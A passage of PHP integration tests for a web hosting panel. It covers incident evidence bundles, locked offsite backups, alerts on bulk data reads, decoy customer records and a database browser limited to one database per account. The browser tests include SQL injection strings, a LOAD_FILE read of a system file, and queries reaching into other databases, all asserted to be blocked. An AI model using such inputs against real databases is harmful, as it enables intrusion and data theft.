        assert_same('code in shared/ (survives deploys)', $hit[0]['why'] ?? null, json_encode($summary['suspicious']));
        $planted = $hit[0]['path'];
        assert_same([], $found('/storage/framework/views/abc123.php'), 'compiled views are expected');
        assert_same([], $found('/.cache/composer/.htaccess'), 'so is Composer\'s cache');
        assert_true($summary['files'] > 0 && $summary['sent'] === true);

        // The bundle: the panel's records and the server's archive, checksummed, also offered for download.
        $bundle = (string) $incident['evidence_path'];
        assert_same("/srv/mh-test/incidents/{$incident['name']}.tar.gz", $bundle);
        assert_same($incident['evidence_sha256'], hash_file('sha256', $bundle));
        assert_same($incident['evidence_sha256'], hash_file('sha256', \ManageHost\Security\Evidence::downloadPath($id)));
        $out = sys_get_temp_dir() . '/mh-inc-' . bin2hex(random_bytes(3));
        mkdir($out);
        exec('tar -xzf ' . escapeshellarg($bundle) . ' -C ' . escapeshellarg($out), $_, $code);
        assert_same(0, $code);
        $dir = "{$out}/{$incident['name']}";
        foreach (['README.txt', 'MANIFEST.sha256', 'control/security-events.tsv', 'control/audit-log.tsv', 'server-1.tar.gz'] as $f) {
            assert_true(is_file("{$dir}/{$f}"), $f);
        }
        exec('cd ' . escapeshellarg($dir) . ' && sha256sum -c --quiet MANIFEST.sha256 2>&1', $check, $code);
        assert_same(0, $code, implode("\n", $check));
        exec('tar -xzf ' . escapeshellarg("{$dir}/server-1.tar.gz") . ' -C ' . escapeshellarg($dir), $_, $code);
        foreach (['ps.txt', 'files.tsv', 'suspicious.tsv', 'planted.tar.gz', 'collected.txt', 'MANIFEST.sha256'] as $f) {
            assert_true(is_file("{$dir}/server-1/{$f}"), "server-1/{$f}");
        }
        assert_true(str_contains((string) file_get_contents("{$dir}/server-1/files.tsv"), $planted));
        exec('tar -tzf ' . escapeshellarg("{$dir}/server-1/planted.tar.gz"), $listed);
        assert_true(in_array(ltrim($planted, '/'), $listed, true), 'the planted file is copied');
        assert_same([], array_filter($listed, static fn ($l) => str_contains($l, 'framework/views')), 'compiled views are not');
        exec('rm -rf ' . escapeshellarg($out));

        // Step 6: the webhook secret and SSH keys.
        $secret = (string) $site['webhook_secret'];
        [$done, $secrets] = $incidents->rotate($site, ['webhook', 'ssh_keys'], $admin);
        Itest::work();
        assert_true($secret !== (string) $db->scalar('SELECT webhook_secret FROM sites WHERE id = ?', [$site['id']]), 'new webhook secret');
        assert_same(2, count($done), json_encode($done));
        assert_same([], $secrets);

        $incidents->note($site, $admin, 'note', 'Way in: an upload form without type checks.');
        $report = $incidents->report($db->first('SELECT * FROM incidents WHERE id = ?', [$id]), $site, 'Ops');
        assert_true(str_contains($report, 'Reference: ' . $incident['name']));
        assert_true(str_contains($report, 'Way in: an upload form without type checks.'));
        assert_true(str_contains($report, 'Evidence collected: ' . $bundle));
        $incidents->close($db->first('SELECT * FROM incidents WHERE id = ?', [$id]), $admin);
        assert_same(null, $incidents->current($site));
        $again = $incidents->open($site, gmdate('Y-m-d H:i'), $admin);
        assert_same($incident['name'] . '-2', $again['name'], 'a second incident the same day');
        $incidents->close($again, $admin);
    } finally {
        @unlink($planted);
        @unlink($compiled);
        $db->query("DELETE FROM incidents WHERE site_id = ?", [$site['id']]);
        exec('rm -rf /srv/mh-test/incidents');
    }
});

test('integration: data defence: a locked copy at a second provider, bulk reads noticed, and decoy customers planted and watched', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $owner = $db->first('SELECT * FROM users WHERE id = ?', [$site['user_id']]);
    $admin = (int) Itest::$admin['id'];
    $saved = Config::all();
    $service = new DatabaseService($db, Itest::$queue);
    $dbId = null;
    try {
        // ---- 1. The locked copy (needs the S3 test server).
        if ($endpoint = getenv('MH_TEST_S3')) {
            $locked = new \ManageHost\Backup\S3Client($endpoint, 'us-east-1', 'mh-locked', 'testing', 'testing', true, 5 * 1048576);
            $headers = $locked->sign('PUT', '', [], ['x-amz-bucket-object-lock-enabled' => 'true'], hash('sha256', ''));
            $ch = curl_init("{$endpoint}/mh-locked");
            curl_setopt_array($ch, [CURLOPT_CUSTOMREQUEST => 'PUT', CURLOPT_RETURNTRANSFER => true, CURLOPT_HTTPHEADER => array_map(fn ($k, $v) => "{$k}: {$v}", array_keys($headers), $headers)]);
            curl_exec($ch);
            Config::set(Config::merge(Config::all(), ['backups' => ['offsite' => ['endpoint' => $endpoint, 'region' => 'us-east-1', 'bucket' => 'mh-locked', 'access_key' => 'testing', 'secret_key' => 'testing', 'path_style' => true, 'retain_days' => 2, 'mode' => 'COMPLIANCE']]]));
            assert_true(\ManageHost\Backup\Offsite::enabled());
            $main = \ManageHost\Backup\S3Client::fromConfig((array) Config::get('backups.s3'));
            $prefix = \ManageHost\Backup\Offsite::prefix();
            $file = tempnam(sys_get_temp_dir(), 'mh-off');
            file_put_contents($file, random_bytes(7 * 1048576)); // bigger than a part: sent in pieces
            $key = "{$prefix}sites/bob-app.test/2026/itest-offsite.tar.mhenc";
            $main->putFile($key, $file);
            $main->putFile("{$prefix}logs/server-1/itest.mhlogs.mhenc", __FILE__);
            $main->putFile('someone-else/not-ours.bin', __FILE__);
            $backupId = (int) $db->insert('backups', ['site_id' => $site['id'], 'kind' => 'site', 'label' => 'bob-app.test', 'status' => 'done', 'trigger_type' => 'manual', 'storage_key' => $key, 'size_bytes' => 7 * 1048576, 'encrypted' => 1,
                'started_at' => gmdate('Y-m-d H:i:s', time() - 8 * 3600), 'finished_at' => gmdate('Y-m-d H:i:s', time() - 7 * 3600)]);
            assert_same([$backupId], array_map('intval', array_column(\ManageHost\Backup\Offsite::late($db), 'id')), 'late: not copied yet');
            assert_true(isset(array_column((new \ManageHost\Alerts\Alerts($db))->conditions(time()), null, 'key')['backup.offsite_late']));

            $offsite = \ManageHost\Backup\Offsite::fromConfig($db);
            $tmp = '/srv/mh-test/backups/offsite-tmp';
            $r = (new \ManageHost\Backup\Offsite($db, $main, $locked, $prefix, 2, 'COMPLIANCE', $tmp))->run(600);
            assert_same(0, $r['failed'], implode('; ', $r['errors']));
            assert_true($r['copied'] >= 2, json_encode($r));
            assert_same([], \ManageHost\Backup\Offsite::late($db));
            assert_same(null, $locked->head('someone-else/not-ours.bin'), 'only this platform\'s objects');
            $row = $db->first('SELECT * FROM offsite_copies WHERE object_key = ?', [$key]);
            assert_same('copied', $row['status']);
            assert_same(7 * 1048576, (int) $row['size']);
            $lock = $locked->retention($key, $row['version_id']);
            assert_same('COMPLIANCE', $lock['mode']);
            assert_true($lock['until'] > time() + 86400, 'locked for the retention');
            // Nobody can delete that version now, not even with this key.
            $delete = $locked->sign('DELETE', $key, ['versionId' => (string) $row['version_id']], [], hash('sha256', ''));
            $ch = curl_init("{$endpoint}/mh-locked/" . implode('/', array_map('rawurlencode', explode('/', $key))) . '?versionId=' . rawurlencode((string) $row['version_id']));
            curl_setopt_array($ch, [CURLOPT_CUSTOMREQUEST => 'DELETE', CURLOPT_RETURNTRANSFER => true, CURLOPT_HTTPHEADER => array_map(fn ($k, $v) => "{$k}: {$v}", array_keys($delete), $delete)]);
            curl_exec($ch);
            assert_true(curl_getinfo($ch, CURLINFO_RESPONSE_CODE) >= 400, 'deleting a locked copy is refused');
            assert_same(7 * 1048576, $locked->head($key));
            assert_same(0, (new \ManageHost\Backup\Offsite($db, $main, $locked, $prefix, 2, 'COMPLIANCE', $tmp))->run(600)['copied'], 'copied once');
            assert_true(str_contains(implode("\n", $offsite->test()), 'Object Lock is on'));
            // A bucket without Object Lock is refused by the test.
            $plain = new \ManageHost\Backup\Offsite($db, $main, $main, $prefix, 2);
            assert_throws(\ManageHost\Backup\S3Exception::class, fn () => $plain->test());
            $db->query('DELETE FROM backups WHERE id = ?', [$backupId]);
            @unlink($file);
        }

        // ---- 2. A database read in bulk.
        [$dbId, $name, $user, $pw] = $service->create($owner, 'watched', (int) $site['id'], $admin);
        assert_same('done', Itest::work()['status']);
        Itest::$root->exec("CREATE TABLE `{$name}`.users (id BIGINT UNSIGNED AUTO_INCREMENT PRIMARY KEY, name VARCHAR(255) NOT NULL, email VARCHAR(255) NOT NULL UNIQUE, password VARCHAR(255) NOT NULL, created_at TIMESTAMP NULL)");
        Itest::$root->exec("INSERT INTO `{$name}`.users (name, email, password) SELECT CONCAT('User ', n), CONCAT('u', n, '@example.com'), 'x' FROM (SELECT a.N + b.N * 10 + c.N * 100 + d.N * 1000 AS n FROM (SELECT 0 N UNION SELECT 1 UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5 UNION SELECT 6 UNION SELECT 7 UNION SELECT 8 UNION SELECT 9) a, (SELECT 0 N UNION SELECT 1 UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5 UNION SELECT 6 UNION SELECT 7 UNION SELECT 8 UNION SELECT 9) b, (SELECT 0 N UNION SELECT 1 UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5 UNION SELECT 6 UNION SELECT 7 UNION SELECT 8 UNION SELECT 9) c, (SELECT 0 N UNION SELECT 1 UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5 UNION SELECT 6 UNION SELECT 7 UNION SELECT 8 UNION SELECT 9) d) nums");
        $app = new PDO("mysql:host=127.0.0.1;dbname={$name}", $user, $pw, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
        Config::set(Config::merge(Config::all(), ['data_watch' => ['enabled' => true, 'db_rows_floor' => 1000, 'factor' => 10, 'http_mb_floor' => 1]]));
        // Two weeks of a quiet site: its busiest minute reads 50 rows.
        $now = time();
        for ($h = 1; $h <= 72; $h++) {
            $db->query('INSERT INTO data_reads (site_id, server_id, hour, db_rows, db_rows_max_minute, http_ip_bytes_max) VALUES (?, 1, ?, 500, 50, 20000) ON DUPLICATE KEY UPDATE db_rows = 500, db_rows_max_minute = 50, http_ip_bytes_max = 20000', [$site['id'], gmdate('Y-m-d H:00:00', $now - $h * 3600)]);
        }
        $watch = new \ManageHost\Security\DataWatch($db);
        $state = [];
        assert_same(0, $watch->checkDatabase(1, Itest::$root, $state, $now - 60), 'the first look only notes the counters');
        $app->query('SELECT * FROM users WHERE id < 20')->fetchAll();
        assert_same(0, $watch->checkDatabase(1, Itest::$root, $state, $now - 30), 'normal use');
        $app->query('SELECT * FROM users')->fetchAll(); // 10,000 rows: a dump
        assert_same(1, $watch->checkDatabase(1, Itest::$root, $state, $now), 'a dump');
        $e = $db->first("SELECT * FROM security_events WHERE kind = 'bulk_read_db' AND site_id = ? ORDER BY id DESC LIMIT 1", [$site['id']]);
        assert_same('critical', $e['severity']);
        assert_true(str_contains($e['summary'], '10,') && str_contains((string) $e['detail'], $user), $e['summary'] . ' / ' . $e['detail']);
        $app->query('SELECT * FROM users')->fetchAll();
        assert_same(0, $watch->checkDatabase(1, Itest::$root, $state, $now + 1), 'once an hour');
        assert_true((int) $db->scalar('SELECT db_rows_max_minute FROM data_reads WHERE site_id = ? AND server_id = 1 AND hour = ?', [$site['id'], gmdate('Y-m-d H:00:00', $now)]) >= 10000);

        // ---- 3. One address downloading far more than anyone does.
        $http = [];
        \ManageHost\Security\DataWatch::tally($http, $now, '203.0.113.50', '/api/users?page=3', 30 * 1048576);
        \ManageHost\Security\DataWatch::tally($http, $now, '203.0.113.51', '/', 15000);
        assert_same(1, $watch->checkHttp((int) $site['id'], 1, 'bob-app.test', $http, $now));
        assert_same(0, $watch->checkHttp((int) $site['id'], 1, 'bob-app.test', $http, $now), 'once per address an hour');
        $e = $db->first("SELECT * FROM security_events WHERE kind = 'bulk_download' AND site_id = ? ORDER BY id DESC LIMIT 1", [$site['id']]);
        assert_same('203.0.113.50', $e['client_ip']);
        assert_true(str_contains((string) $e['detail'], '/api/users (30 MB)'), (string) $e['detail']);

        // ---- 4. A decoy customer.
        Config::set(Config::merge(Config::all(), ['data_watch' => ['decoy_domain' => 'decoys.platform.test', 'decoy_webhook_secret' => str_repeat('s', 32)]]));
        $decoys = new \ManageHost\Security\Decoys($db, Itest::$queue);
        $database = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        $decoyId = $decoys->plant($database, $admin);
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $decoys->plant($database, $admin), 'one per database');
        assert_same('done', Itest::work()['status']);
        $decoy = $db->first('SELECT * FROM decoys WHERE id = ?', [$decoyId]);
        assert_same(['planted', 'users', 'id', 'email'], [$decoy['status'], $decoy['table_name'], $decoy['key_column'], $decoy['email_column']], (string) $decoy['error']);
        $planted = Itest::$root->query("SELECT name, email, password FROM `{$name}`.users WHERE id = " . (int) $decoy['key_value'])->fetch(PDO::FETCH_ASSOC);
        assert_same([$decoy['first_name'] . ' ' . $decoy['last_name'], $decoy['email']], [$planted['name'], $planted['email']]);
        assert_true(str_starts_with($planted['password'], '$2y$'));

        // The site emailing its customers (a newsletter) reaches the decoy too: expected.
        assert_same(1, $decoys->mail("To: {$decoy['email']}", 'News <news@bob-app.test>', 'Our December offers'));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE kind = 'decoy_mail' AND site_id = ?", [$site['id']]));
        // Anyone else: the table left the site.
        assert_same(1, $decoys->mail(json_encode(['to' => [['email' => strtoupper($decoy['email'])]]]), 'Prize Desk <win@lottery.example>', 'You have won'));
        $e = $db->first("SELECT * FROM security_events WHERE kind = 'decoy_mail' AND site_id = ?", [$site['id']]);
        assert_true(str_contains($e['summary'], 'lottery.example') && str_contains((string) $e['detail'], 'You have won'));
        assert_same(0, $decoys->mail('To: someone@decoys.platform.test', 'x@y.example', ''), 'no decoy named');
        assert_same(2, (int) $db->scalar('SELECT COUNT(*) FROM decoy_mail WHERE decoy_id = ?', [$decoyId]));

        // A request naming it, in the site's access log.
        $home = '/srv/mh-test/sites/' . $site['system_user'];
        $metrics = new \ManageHost\Provisioning\Metrics($db, new TestSystem());
        $metrics->collectSite((int) $site['id'], (string) $site['system_user'], 1, '/srv/mh-test/metrics-state', $now - 60);
        file_put_contents("{$home}/logs/access.log", '198.51.100.23 - - [' . date('d/M/Y:H:i:s O', $now) . '] "GET /api/users?email=' . rawurlencode($decoy['email']) . " HTTP/2.0\" 200 512 \"-\" \"curl\" cf_ray=abc-LHR rt=0.010\n", FILE_APPEND);
        $metrics->collectSite((int) $site['id'], (string) $site['system_user'], 1, '/srv/mh-test/metrics-state', $now);
        $e = $db->first("SELECT * FROM security_events WHERE kind = 'decoy_seen' AND site_id = ?", [$site['id']]);
        assert_true($e !== null, 'a request naming the decoy');
        assert_same('198.51.100.23', $e['client_ip']);

        // Removing it takes the row out again.
        $decoys->remove($decoy, $admin);
        assert_same('done', Itest::work()['status']);
        assert_same('removed', $db->scalar('SELECT status FROM decoys WHERE id = ?', [$decoyId]));
        assert_same(0, (int) Itest::$root->query("SELECT COUNT(*) FROM `{$name}`.users WHERE email = " . Itest::$root->quote($decoy['email']))->fetchColumn());
        assert_same(10000, (int) Itest::$root->query("SELECT COUNT(*) FROM `{$name}`.users")->fetchColumn(), 'nothing else touched');

        // A table that can't take one says why.
        Itest::$root->exec("CREATE TABLE `{$name}`.teams (id INT PRIMARY KEY)");
        Itest::$root->exec("DROP TABLE `{$name}`.users");
        Itest::$root->exec("CREATE TABLE `{$name}`.customers (id INT AUTO_INCREMENT PRIMARY KEY, email VARCHAR(191) NOT NULL, team_id INT NOT NULL, FOREIGN KEY (team_id) REFERENCES teams (id))");
        $failed = $decoys->plant($database, $admin);
        Itest::work();
        $row = $db->first('SELECT status, error FROM decoys WHERE id = ?', [$failed]);
        assert_same('failed', $row['status']);
        assert_true(str_contains((string) $row['error'], 'team_id must link to another table'), (string) $row['error']);
    } finally {
        Config::set($saved);
        $db->query("DELETE FROM security_events WHERE kind IN ('bulk_read_db','bulk_download','decoy_mail','decoy_seen')");
        $db->query('DELETE FROM data_reads WHERE site_id = ?', [$site['id']]);
        $db->query('DELETE FROM decoys WHERE site_id = ?', [$site['id']]);
        $db->query('DELETE FROM offsite_copies');
        if ($dbId !== null) {
            $service->delete($db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]), $admin);
            Itest::work();
        }
    }
});

test('integration: the Data tab browses, edits, queries and exports through accounts that reach one database only', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $owner = $db->first('SELECT * FROM users WHERE id = ?', [$site['user_id']]);
    $admin = (int) Itest::$admin['id'];
    $service = new DatabaseService($db, Itest::$queue);
    $saved = Config::all();
    $dbId = null;
    $agent = new \ManageHost\Data\Agent($db, static fn (): PDO => Database::connect('', 0, null, 'root', '', '/var/run/mysqld/mysqld.sock')->pdo(), 1);
    \ManageHost\Data\Requests::$inline = static function () use ($agent): void { $agent->tick(); };
    try {
        [$dbId, $name] = $service->create($owner, 'browse', (int) $site['id'], $admin);
        assert_same('done', Itest::work()['status']);
        $database = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        $other = ['name' => (string) Config::get('db.name', 'managehost_itest')]; // the panel's own database
        Itest::$root->exec("CREATE TABLE `{$name}`.teams (id INT PRIMARY KEY, title VARCHAR(50) NOT NULL)");
        Itest::$root->exec("CREATE TABLE `{$name}`.users (id INT UNSIGNED AUTO_INCREMENT PRIMARY KEY, email VARCHAR(191) NOT NULL UNIQUE, name VARCHAR(100) NULL, password VARCHAR(255) NOT NULL DEFAULT '', role ENUM('member','owner') NOT NULL DEFAULT 'member', bio TEXT NULL, avatar BLOB NULL, team_id INT NULL, KEY idx_team (team_id), FOREIGN KEY (team_id) REFERENCES teams (id))");
        Itest::$root->exec("INSERT INTO `{$name}`.teams VALUES (1, 'Red')");
        Itest::$root->exec("INSERT INTO `{$name}`.users (email, name, password, avatar, team_id) VALUES ('ann@example.com', 'Ann', 'secret-hash', 0xFF00FE, 1), ('bob@example.com', 'Bob', 'x', NULL, NULL), ('cat@example.com', NULL, 'y', NULL, 1)");
        Itest::$root->exec("CREATE TABLE `{$name}`.notes (body TEXT)");
        Itest::$root->exec("CREATE VIEW `{$name}`.team_users AS SELECT u.email, t.title FROM `{$name}`.users u JOIN `{$name}`.teams t ON t.id = u.team_id");
        $req = new \ManageHost\Data\Requests($db);
        $ask = fn (string $kind, array $r, bool $writes = false) => $req->ask($database, $kind, $r, $admin, $writes, $r['sql'] ?? $kind);

        // What's there.
        $tables = $ask('tables', []);
        assert_same(['notes', 'team_users', 'teams', 'users'], array_column($tables['tables'], 'name'));
        assert_true($tables['tables'][1]['view']);
        $st = $ask('structure', ['table' => 'users']);
        assert_same(['id', 'email', 'name', 'password', 'role', 'bio', 'avatar', 'team_id'], array_column($st['columns'], 'name'));
        assert_same(['member', 'owner'], $st['columns'][4]['options']);
        assert_true($st['columns'][3]['sensitive'] && !$st['columns'][1]['sensitive']);
        assert_same(['PRIMARY', 'email', 'idx_team'], array_column($st['indexes'], 'name'));
        assert_same('teams', $st['foreign'][0]['table']);
        assert_true(str_contains((string) $st['create'], 'CREATE TABLE `users`'));
        assert_same('users', $ask('structure', ['table' => 'teams'])['referenced_by'][0]['table']);
        assert_same(null, $db->scalar('SELECT result FROM db_requests WHERE database_id = ? AND result IS NOT NULL LIMIT 1', [$dbId]), 'answers are cleared once read');

        // Rows: pages, sorting, filters, search; binary shown as bytes.
        $page = $ask('rows', ['table' => 'users', 'per' => 2, 'page' => 1, 'sort' => 'email', 'dir' => 'desc']);
        assert_same(3, $page['total']);
        assert_same(['id'], $page['key']);
        assert_same(['cat@example.com', 'bob@example.com'], array_column($page['rows'], 1));
        $all = $ask('rows', ['table' => 'users']);
        assert_same(['bin' => 3, 'hex' => 'ff00fe'], $all['rows'][0][6]);
        $f = $ask('rows', ['table' => 'users', 'filters' => [['column' => 'name', 'op' => 'null'], ['column' => 'team_id', 'op' => '=', 'value' => '1']]]);
        assert_same(['cat@example.com'], array_column($f['rows'], 1));
        assert_same(0, $ask('rows', ['table' => 'users', 'search' => "bob' OR '1'='1"])['total'], 'quotes are only text');
        assert_same(['bob@example.com'], array_column($ask('rows', ['table' => 'users', 'search' => 'bob@'])['rows'], 1));
        assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('rows', ['table' => "users` UNION SELECT 1 --"]));
        assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('rows', ['table' => 'user']));

        // Changing rows needs the panel to have confirmed it (writes = 1), and goes by the primary key.
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('save', ['table' => 'users', 'key' => ['id' => 2], 'values' => ['name' => 'Bobby']]));
        assert_true(str_contains($e->getMessage(), 'confirmed'), $e->getMessage());
        $r = $ask('save', ['table' => 'users', 'key' => ['id' => '2'], 'values' => ['name' => ['null' => false, 'value' => 'Bobby'], 'bio' => ['null' => true]]], true);
        assert_same(1, $r['affected']);
        assert_same('Bob', $r['before']['name']);
        assert_same('Bobby', $r['after']['name']);
        assert_same('Bobby', Itest::$root->query("SELECT name FROM `{$name}`.users WHERE id = 2")->fetchColumn());
        $r = $ask('save', ['table' => 'users', 'key' => null, 'values' => ['email' => ['value' => 'dan@example.com'], 'role' => ['value' => 'owner']]], true);
        assert_same('4', $r['insert_id']);
        assert_same('owner', $r['after']['role']);
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('save', ['table' => 'users', 'key' => null, 'values' => ['email' => ['value' => 'ann@example.com']]], true));
        assert_true(str_contains($e->getMessage(), 'Duplicate'), $e->getMessage());
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('save', ['table' => 'users', 'key' => ['id' => '1'], 'values' => ['email' => ['null' => true]]], true));
        assert_true(str_contains($e->getMessage(), "can't be empty"), $e->getMessage());
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('save', ['table' => 'notes', 'key' => ['body' => 'x'], 'values' => ['body' => 'y']], true));
        assert_true(str_contains($e->getMessage(), 'no primary key'), $e->getMessage());
        assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('save', ['table' => 'team_users', 'key' => null, 'values' => ['email' => 'x']], true));
        $r = $ask('delete', ['table' => 'users', 'key' => ['id' => '4']], true);
        assert_same(1, $r['affected']);
        assert_same('dan@example.com', $r['before']['email']);
        assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('delete', ['table' => 'users', 'key' => ['id' => '4']], true));

        // Queries: reads as the read-only account, writes only when confirmed, never beyond this database.
        $q = $ask('query', ['sql' => 'SELECT email FROM users ORDER BY id'], false);
        assert_same([['ann@example.com'], ['bob@example.com'], ['cat@example.com']], $q['rows']);
        assert_same('email', $q['columns'][0]['name']);
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => "UPDATE users SET name = 'x'"], false));
        assert_true(str_contains($e->getMessage(), 'confirm'), $e->getMessage());
        assert_same(null, Itest::$root->query("SELECT name FROM `{$name}`.users WHERE id = 3")->fetchColumn(), 'not run');
        // Even a write dressed up as a read is refused by the read-only account.
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => "SELECT * FROM users FOR UPDATE"], false));
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => "SELECT email FROM `{$other['name']}`.users"], false));
        assert_true(str_contains($e->getMessage(), 'denied') || str_contains($e->getMessage(), 'Not allowed'), $e->getMessage());
        assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => 'SELECT * FROM mysql.user'], false));
        $q = $ask('query', ['sql' => "SELECT LOAD_FILE('/etc/hostname') AS f"], false);
        assert_same([[null]], $q['rows'], 'no FILE privilege: LOAD_FILE gives NULL');
        $q = $ask('query', ['sql' => "UPDATE users SET name = 'Cat' WHERE id = 3"], true);
        assert_same(1, $q['affected']);
        assert_true($q['write']);
        $q = $ask('query', ['sql' => 'ALTER TABLE notes ADD COLUMN id INT AUTO_INCREMENT PRIMARY KEY FIRST'], true);
        assert_same(0, $q['affected']);
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => 'CREATE VIEW v AS SELECT 1'], true));
        assert_true(str_contains($e->getMessage(), 'denied') || str_contains($e->getMessage(), 'Not allowed'), 'no views: they would belong to the panel account');
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => "CREATE TABLE `{$other['name']}`.planted (id INT)"], true));
        assert_true(str_contains($e->getMessage(), 'denied') || str_contains($e->getMessage(), 'Not allowed'), $e->getMessage());
        // The accounts: local only, this database only, made without the binary log.
        $grants = Itest::$root->query("SHOW GRANTS FOR 'mh_ro_{$dbId}'@'localhost'")->fetchAll(PDO::FETCH_COLUMN);
        assert_same(2, count($grants));
        assert_true(str_contains($grants[1], "GRANT SELECT, SHOW VIEW ON `{$name}`.*"), $grants[1]);
        $grants = implode("\n", Itest::$root->query("SHOW GRANTS FOR 'mh_rw_{$dbId}'@'localhost'")->fetchAll(PDO::FETCH_COLUMN));
        assert_true(str_contains($grants, "GRANT USAGE ON *.* TO `mh_rw_{$dbId}`@`localhost`") && str_contains($grants, "ON `{$name}`.* TO"), $grants);
        assert_true(!str_contains($grants, 'FILE') && !str_contains($grants, 'CREATE VIEW') && !str_contains($grants, 'TRIGGER') && !str_contains($grants, 'CREATE ROUTINE'), $grants);

        // Long reads stop at the row limit (and the server stops sending), and at the time limit.
        Config::set(Config::merge(Config::all(), ['data_browser' => ['max_rows' => 10, 'timeout' => 2]]));
        $q = $ask('query', ['sql' => 'SELECT a.id FROM users a, users b, users c, users d'], false);
        assert_same(10, count($q['rows']));
        assert_true($q['more']);
        assert_same(3, count($ask('query', ['sql' => 'SELECT id FROM users'], false)['rows']), 'the account still works after being cut off');
        $t = microtime(true);
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => 'SELECT SLEEP(10) FROM users'], false));
        assert_true(microtime(true) - $t < 8 && str_contains($e->getMessage(), 'Stopped after 2 seconds'), $e->getMessage());
        $t = microtime(true);
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $ask('query', ['sql' => 'UPDATE users SET name = SLEEP(10) WHERE id = 1'], true));
        assert_true(microtime(true) - $t < 8 && str_contains($e->getMessage(), 'Stopped after 2 seconds'), $e->getMessage());
        assert_same('Ann', Itest::$root->query("SELECT name FROM `{$name}`.users WHERE id = 1")->fetchColumn(), 'rolled back');
        Config::set($saved);

        // Requests nobody picked up are never run later.
        \ManageHost\Data\Requests::$inline = null;
        $late = $req->submit($database, 'query', ['sql' => "UPDATE users SET name = 'late'"], $admin, true, 'late');
        $e = assert_throws(\ManageHost\Data\BrowserException::class, fn () => $req->wait($late, 9));
        assert_true(str_contains($e->getMessage(), "didn't answer"), $e->getMessage());
        assert_same(0, $agent->tick());
        assert_same('expired', $db->scalar('SELECT status FROM db_requests WHERE id = ?', [$late]));
        $db->query("UPDATE db_requests SET status = 'queued', created_at = UTC_TIMESTAMP(3) - INTERVAL 2 MINUTE WHERE id = ?", [$late]);
        assert_same(0, $agent->tick(), 'too old to start');
        \ManageHost\Data\Requests::$inline = static function () use ($agent): void { $agent->tick(); };

        // A DROP run from the Data tab is a warning that says where it came from, not an unexplained critical.
        $ask('query', ['sql' => 'DROP TABLE notes'], true);
        assert_true((bool) $db->scalar("SELECT 1 FROM db_requests WHERE database_id = ? AND writes = 1 AND summary REGEXP '(^|[^A-Za-z_])(DROP|TRUNCATE)[[:space:]]'", [$dbId]));

        // Exports: the whole database as .sql.gz, a table and a query as CSV; made by the job, then downloadable.
        $exports = new \ManageHost\Data\Exports($db);
        $id = $exports->request($database, 'database', null, null, 'sql', $admin, Itest::$queue);
        assert_same('done', Itest::work()['status']);
        $row = $exports->available($id);
        assert_true($row !== null, 'ready');
        $sql = gzdecode((string) file_get_contents(\ManageHost\Data\Exports::path($id)));
        assert_true(str_contains($sql, 'CREATE TABLE `users`') && str_contains($sql, 'ann@example.com') && str_contains($sql, 'CREATE TABLE `teams`'), substr($sql, 0, 300));
        assert_true(!str_contains($sql, 'CREATE DATABASE') && !str_contains($sql, 'GTID_PURGED'));
        assert_true(str_ends_with((string) $row['filename'], '.sql.gz') && str_starts_with((string) $row['filename'], $name));
        $id = $exports->request($database, 'table', 'users', null, 'csv', $admin, Itest::$queue);
        Itest::work();
        $csv = (string) file_get_contents(\ManageHost\Data\Exports::path($id));
        assert_true(str_starts_with($csv, "\xEF\xBB\xBFid,email,name"), substr($csv, 0, 60));
        assert_same(3, (int) $db->scalar('SELECT rows_written FROM db_exports WHERE id = ?', [$id]));
        $id = $exports->request($database, 'query', null, "SELECT email FROM users WHERE team_id = 1 ORDER BY id", 'csv', $admin, Itest::$queue);
        Itest::work();
        assert_same("\xEF\xBB\xBFemail\nann@example.com\ncat@example.com\n", (string) file_get_contents(\ManageHost\Data\Exports::path($id)));
        $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $exports->request($database, 'query', null, 'DELETE FROM users', 'csv', $admin, Itest::$queue));
        assert_true(str_contains(implode(' ', $e->errors), 'reads'));
        $id = $exports->request($database, 'table', 'nope', null, 'sql', $admin, Itest::$queue);
        assert_same('failed', Itest::work()['status']);
        assert_same('failed', $db->scalar('SELECT status FROM db_exports WHERE id = ?', [$id]));

        // From another server: pieces sent with its token, only from its address.
        $token = bin2hex(random_bytes(24));
        $oldIp = $db->scalar('SELECT private_ip FROM servers WHERE id = 1');
        $ip = (string) ($oldIp ?? '10.20.30.40');
        $db->query('UPDATE servers SET private_ip = ? WHERE id = 1', [$ip]);
        $remote = $db->insert('db_exports', ['database_id' => $dbId, 'server_id' => 1, 'scope' => 'database', 'format' => 'sql', 'filename' => 'x.sql.gz', 'status' => 'running', 'size_bytes' => 10, 'token_hash' => hash('sha256', $token), 'created_at' => gmdate('Y-m-d H:i:s')]);
